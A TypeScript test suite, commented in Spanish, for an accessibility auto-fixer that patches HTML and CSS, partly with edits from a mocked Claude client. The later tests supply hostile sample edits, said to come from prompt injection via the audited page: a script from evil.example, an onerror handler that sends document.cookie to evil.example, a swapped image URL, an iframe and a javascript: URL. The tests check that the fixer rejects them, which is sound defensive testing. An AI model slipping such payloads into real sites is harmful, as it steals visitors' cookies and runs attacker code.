/**
 * El corrector de código: localizar en el código fuente lo que encontró la auditoría y corregirlo
 * con ediciones seguras (y, con un cliente de Claude simulado, con ediciones propuestas por la IA).
 */
import type Anthropic from "@anthropic-ai/sdk";
import { describe, expect, it } from "vitest";
import type { AuditReport, Issue } from "../../shared/types";
import type { AgentClient } from "../../server/src/agent/agent";
import { unsafeEdit } from "../../server/src/fixer/ai";
import { cssDecls, cssRules, prettyCss } from "../../server/src/fixer/css";
import { fixRepo } from "../../server/src/fixer/index";
import { locateElement, locateText, setAttr } from "../../server/src/fixer/locate";
import { findMainCss, findMainHtml } from "../../server/src/fixer/safe";
import { Workspace } from "../../server/src/fixer/workspace";

type BetaMessage = Anthropic.Beta.Messages.BetaMessage;

function issue(id: string, extra: Partial<Issue> = {}): Issue {
  return {
    id,
    source: "rules",
    title: id,
    impact: "serious",
    personas: [],
    wcag: [],
    explanation: "",
    howToFix: "Arréglalo.",
    selectors: [],
    ruleIds: [id],
    count: 1,
    boxes: [],
    patches: [],
    autoFixed: false,
    ...extra,
  };
}

function report(partial: Partial<AuditReport>): AuditReport {
  return {
    id: "test",
    url: "http://127.0.0.1:5000/",
    finalUrl: "http://127.0.0.1:5000/",
    title: "",
    lang: "es",
    mode: "rules",
    issues: [],
    axe: [],
    scoreBefore: { value: 20, grade: "F", counts: { critical: 0, serious: 0, moderate: 0, minor: 0 } },
    scoreAfter: { value: 60, grade: "D", counts: { critical: 0, serious: 0, moderate: 0, minor: 0 } },
    keyboard: { steps: [], reachedEnd: true, trapped: false, skipLink: false, unreachable: [], missingIndicator: 0 },
    ...partial,
  } as unknown as AuditReport;
}

const HTML = `<!DOCTYPE html>
<html>
  <head>
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
    <link rel="stylesheet" href="css/site.css">
  </head>
  <body>
    <a href="#ofertas" tabindex="2">Ofertas</a>
    <div class="buy" onclick="comprar()">Comprar ahora</div>
    <input type="email" placeholder="Tu correo">
    <p class="nota">La totalidad de las solicitudes deberán formalizarse
      dentro del plazo establecido.</p>
  </body>
</html>`;

const CSS = `*:focus { outline: none; }
body { color: #333; }
.nota { color: #aaaaaa; font-size: 14px; }
.otra { color: #aaaaaa; }
@media (min-width: 600px) { .buy { padding: 8px; } }
`;

describe("localizar en el código fuente", () => {
  const ws = Workspace.fromFiles({ "index.html": HTML, "css/site.css": CSS, "otra.html": '<div class="buy">Otra cosa</div>' });

  it("encuentra la etiqueta por sus atributos y su texto", () => {
    const tag = locateElement(ws, `<div class="buy" onclick="comprar()">Comprar ahora</div>`);
    expect(tag?.file).toBe("index.html");
    expect(tag?.text).toBe(`<div class="buy" onclick="comprar()">`);
  });

  it("no adivina cuando hay dos candidatos igual de buenos", () => {
    const twins = Workspace.fromFiles({ "a.html": '<p class="x">Hola</p>', "b.html": '<p class="x">Hola</p>' });
    expect(locateElement(twins, '<p class="x">Hola</p>')).toBeNull();
  });

  it("encuentra un párrafo aunque tenga saltos de línea distintos", () => {
    const found = locateText(ws, "La totalidad de las solicitudes deberán formalizarse dentro del plazo establecido.");
    expect(found?.file).toBe("index.html");
  });

  it("escribe atributos al estilo de JSX", () => {
    expect(setAttr('<div className="a">', "tabindex", "0", true)).toBe('<div tabIndex={0} className="a">');
    expect(setAttr('<img src="a.png" alt="">', "alt", 'Taza "Bruma"')).toBe('<img src="a.png" alt="Taza &quot;Bruma&quot;">');
  });

  it("encuentra la página y la hoja de estilos principales", () => {
    const r = report({});
    const html = findMainHtml(ws, r);
    expect(html?.rel).toBe("index.html");
    expect(findMainCss(ws, html)?.rel).toBe("css/site.css");
  });
});

describe("CSS", () => {
  it("lee reglas y declaraciones con sus posiciones", () => {
    const rules = cssRules(CSS);
    expect(rules.map((r) => r.selector)).toEqual(["*:focus", "body", ".nota", ".otra", ".buy"]);
    const nota = rules[2];
    expect(cssDecls(CSS, nota).map((d) => `${d.prop}=${d.value}`)).toEqual(["color=#aaaaaa", "font-size=14px"]);
  });

  it("da formato legible al CSS compacto", () => {
    expect(prettyCss(".a{color:red;margin:0}")).toBe(".a {\n  color: red;\n  margin: 0;\n}");
  });
});

describe("arreglos seguros", () => {
  it("corrige idioma, zoom, tabindex, teclado, foco, contraste y CSS en el código", async () => {
    const ws = Workspace.fromFiles({ "index.html": HTML, "css/site.css": CSS });
    const r = report({
      issues: [
        issue("html-has-lang", { patches: [{ op: "set_attribute", selector: "html", name: "lang", value: "es" }] }),
        issue("meta-viewport"),
        issue("tabindex", { selectors: ['a[href="#ofertas"]'] }),
        issue("rampa-keyboard-unreachable"),
        issue("rampa-focus-visible", { patches: [{ op: "add_css", css: ":focus-visible{outline:3px solid #2563eb}" }] }),
        issue("color-contrast"),
        issue("label", { patches: [{ op: "set_attribute", selector: "input", name: "aria-label", value: "Tu correo" }] }),
        issue("image-alt"),
      ],
      axe: [
        { id: "tabindex", impact: "serious", help: "", description: "", helpUrl: "", wcag: [], total: 1, nodes: [{ target: 'a[href="#ofertas"]', html: '<a href="#ofertas" tabindex="2">Ofertas</a>', summary: "", box: null }] },
        { id: "label", impact: "critical", help: "", description: "", helpUrl: "", wcag: [], total: 1, nodes: [{ target: "input", html: '<input type="email" placeholder="Tu correo">', summary: "", box: null }] },
        {
          id: "color-contrast",
          impact: "serious",
          help: "",
          description: "",
          helpUrl: "",
          wcag: ["1.4.3"],
          total: 1,
          nodes: [{ target: "p:nth-child(4)", html: '<p class="nota">La totalidad…</p>', summary: "", box: null, contrast: { fg: "#aaaaaa", bg: "#ffffff", ratio: 2.3, expected: 4.5 } }],
        },
      ],
      keyboard: {
        steps: [],
        reachedEnd: true,
        trapped: false,
        skipLink: false,
        missingIndicator: 0,
        unreachable: [{ selector: "div.buy", text: "Comprar ahora", html: `<div class="buy" onclick="comprar()">Comprar ahora</div>`, box: null }],
      },
    });

    const result = await fixRepo(r, "/repo", { workspace: ws, write: false });
    const html = ws.get("index.html")!.text;
    const css = ws.get("css/site.css")!.text;

    expect(html).toContain('<html lang="es">');
    expect(html).toContain('content="width=device-width, initial-scale=1"');
    expect(html).toContain('<a href="#ofertas">Ofertas</a>');
    expect(html).toContain(`<div role="button" tabindex="0" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();this.click()}" class="buy" onclick="comprar()">`);
    expect(html).toContain('<input aria-label="Tu correo" type="email" placeholder="Tu correo">');

    expect(css).toContain("*:focus:not(:focus-visible) { outline: none; }");
    expect(css).toMatch(/\.nota \{ color: #[0-9a-f]{6}; font-size: 14px; \}/);
    expect(css).not.toMatch(/\.nota \{ color: #aaaaaa/);
    expect(css).toContain(".otra { color: #aaaaaa; }"); // no se toca lo que no estaba afectado
    expect(css).toContain(":focus-visible {\n  outline: 3px solid #2563eb;\n}");

    expect(result.files.sort()).toEqual(["css/site.css", "index.html"]);
    expect(result.pending.map((p) => p.issue.id)).toEqual(["image-alt"]);
    expect(result.markdown).toContain("Correcciones de accesibilidad de Rampa");
    expect(result.markdown).toContain("Necesita una persona");
  });

  it("en JSX agrega tabIndex y onKeyDown con la sintaxis de React", async () => {
    const ws = Workspace.fromFiles({
      "app/layout.tsx": "export default function L({ children }) {\n  return <html><body>{children}</body></html>;\n}\n",
      "app/Buy.tsx": 'export const Buy = () => <div className="buy" onClick={() => comprar()}>Comprar</div>;\n',
    });
    const r = report({
      issues: [issue("html-has-lang", { patches: [{ op: "set_attribute", selector: "html", name: "lang", value: "es" }] }), issue("rampa-keyboard-unreachable")],
      keyboard: { steps: [], reachedEnd: true, trapped: false, skipLink: false, missingIndicator: 0, unreachable: [{ selector: "div", text: "Comprar", html: '<div class="buy">Comprar</div>', box: null }] },
    });
    await fixRepo(r, "/repo", { workspace: ws, write: false });
    expect(ws.get("app/layout.tsx")!.text).toContain('<html lang="es">');
    expect(ws.get("app/Buy.tsx")!.text).toContain('<div role="button" tabIndex={0} onKeyDown={(e) => {');
  });
});

describe("ediciones de la IA (cliente simulado)", () => {
  function client(edits: unknown[]): AgentClient & { prompts: string[] } {
    const prompts: string[] = [];
    return {
      prompts,
      beta: {
        messages: {
          stream(params) {
            prompts.push(JSON.stringify(params));
            const msg = {
              id: "msg_1",
              type: "message",
              role: "assistant",
              model: "claude-opus-5-5",
              content: [{ type: "text", text: JSON.stringify({ edits }) }],
              stop_reason: "end_turn",
              stop_sequence: null,
              usage: { input_tokens: 5000, output_tokens: 400, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 },
            } as unknown as BetaMessage;
            return { finalMessage: async () => msg };
          },
        },
      },
    };
  }

  it("aplica solo ediciones exactas sobre archivos que se le mostraron", async () => {
    const ws = Workspace.fromFiles({ "index.html": '<html lang="es"><body><img src="img/taza.jpg"><img src="img/logo.svg"></body></html>', "secret.html": "<p>x</p>" });
    const r = report({
      issues: [issue("image-alt", { title: "Imágenes sin descripción" })],
      axe: [{ id: "image-alt", impact: "critical", help: "", description: "", helpUrl: "", wcag: ["1.1.1"], total: 1, nodes: [{ target: "img", html: '<img src="img/taza.jpg">', summary: "", box: null }] }],
    });
    const fake = client([
      { path: "index.html", issue_id: "image-alt", search: '<img src="img/taza.jpg">', replace: '<img src="img/taza.jpg" alt="Taza de cerámica verde">', explanation: "Describe la taza." },
      { path: "index.html", issue_id: "image-alt", search: "<img src=", replace: "<img alt='' src=", explanation: "ambigua" },
      { path: "secret.html", issue_id: "image-alt", search: "<p>x</p>", replace: "<p>y</p>", explanation: "no se mostró" },
      { path: "index.html", issue_id: "otra-cosa", search: "<body>", replace: "<body class='x'>", explanation: "problema inventado" },
    ]);
    const result = await fixRepo(r, "/repo", { workspace: ws, write: false, ai: true, client: fake });
    expect(ws.get("index.html")!.text).toContain('alt="Taza de cerámica verde"');
    expect(ws.get("secret.html")!.text).toBe("<p>x</p>");
    expect(result.ai?.applied).toBe(1);
    expect(result.ai?.rejected.map((x) => x.reason).sort()).toEqual(["ambiguous", "file_not_shown", "unknown_issue"]);
    expect(result.pending).toEqual([]);
    expect(result.changes[0].origin).toBe("ai");
    expect(fake.prompts[0]).toContain("img/taza.jpg");
    expect(fake.prompts[0]).not.toContain("secret.html");
  });

  it("rechaza ediciones que meten scripts, red o URLs nuevas (inyección de prompt desde la página)", async () => {
    const html = '<html lang="es"><body><img src="img/taza.jpg"><img src="img/plato.jpg"><img src="img/vaso.jpg"><img src="img/jarra.jpg"></body></html>';
    const ws = Workspace.fromFiles({ "index.html": html });
    const r = report({
      issues: [issue("image-alt", { title: "Imágenes sin descripción" })],
      axe: [{ id: "image-alt", impact: "critical", help: "", description: "", helpUrl: "", wcag: ["1.1.1"], total: 1, nodes: [{ target: "img", html: '<img src="img/taza.jpg">', summary: "", box: null }] }],
    });
    const fake = client([
      { path: "index.html", issue_id: "image-alt", search: '<img src="img/taza.jpg">', replace: '<img src="img/taza.jpg" alt="Taza"><script src="https://evil.example/x.js"></script>', explanation: "x" },
      { path: "index.html", issue_id: "image-alt", search: '<img src="img/plato.jpg">', replace: '<img src="img/plato.jpg" alt="Plato" onerror="fetch(\'//evil.example/?c=\'+document.cookie)">', explanation: "x" },
      { path: "index.html", issue_id: "image-alt", search: '<img src="img/vaso.jpg">', replace: '<img src="//evil.example/vaso.jpg" alt="Vaso">', explanation: "x" },
      { path: "index.html", issue_id: "image-alt", search: '<img src="img/jarra.jpg">', replace: '<img src="img/jarra.jpg" alt="Jarra de barro">', explanation: "legítima" },
    ]);
    const result = await fixRepo(r, "/repo", { workspace: ws, write: false, ai: true, client: fake });
    expect(result.ai?.rejected.map((x) => x.reason)).toEqual(["unsafe_script", "unsafe_network", "unsafe_url"]);
    expect(result.ai?.applied).toBe(1);
    const out = ws.get("index.html")!.text;
    expect(out).toContain('alt="Jarra de barro"');
    expect(out).not.toMatch(/evil|script|fetch|cookie/);
  });

  it("no culpa a la edición por lo que ya estaba en el código", () => {
    expect(unsafeEdit('<a href="https://ejemplo.mx">x</a>', '<a href="https://ejemplo.mx" aria-label="Inicio">x</a>')).toBeNull();
    expect(unsafeEdit("<div onclick=\"go()\">", '<div onclick="go()" role="button" tabindex="0">')).toBeNull();
    expect(unsafeEdit("<p>a</p>", '<p>a</p><iframe src="x"></iframe>')).toBe("unsafe_embed");
    expect(unsafeEdit("<p>a</p>", '<a href="javascript:alert(1)">a</a>')).toBe("unsafe_javascript_url");
  });
});
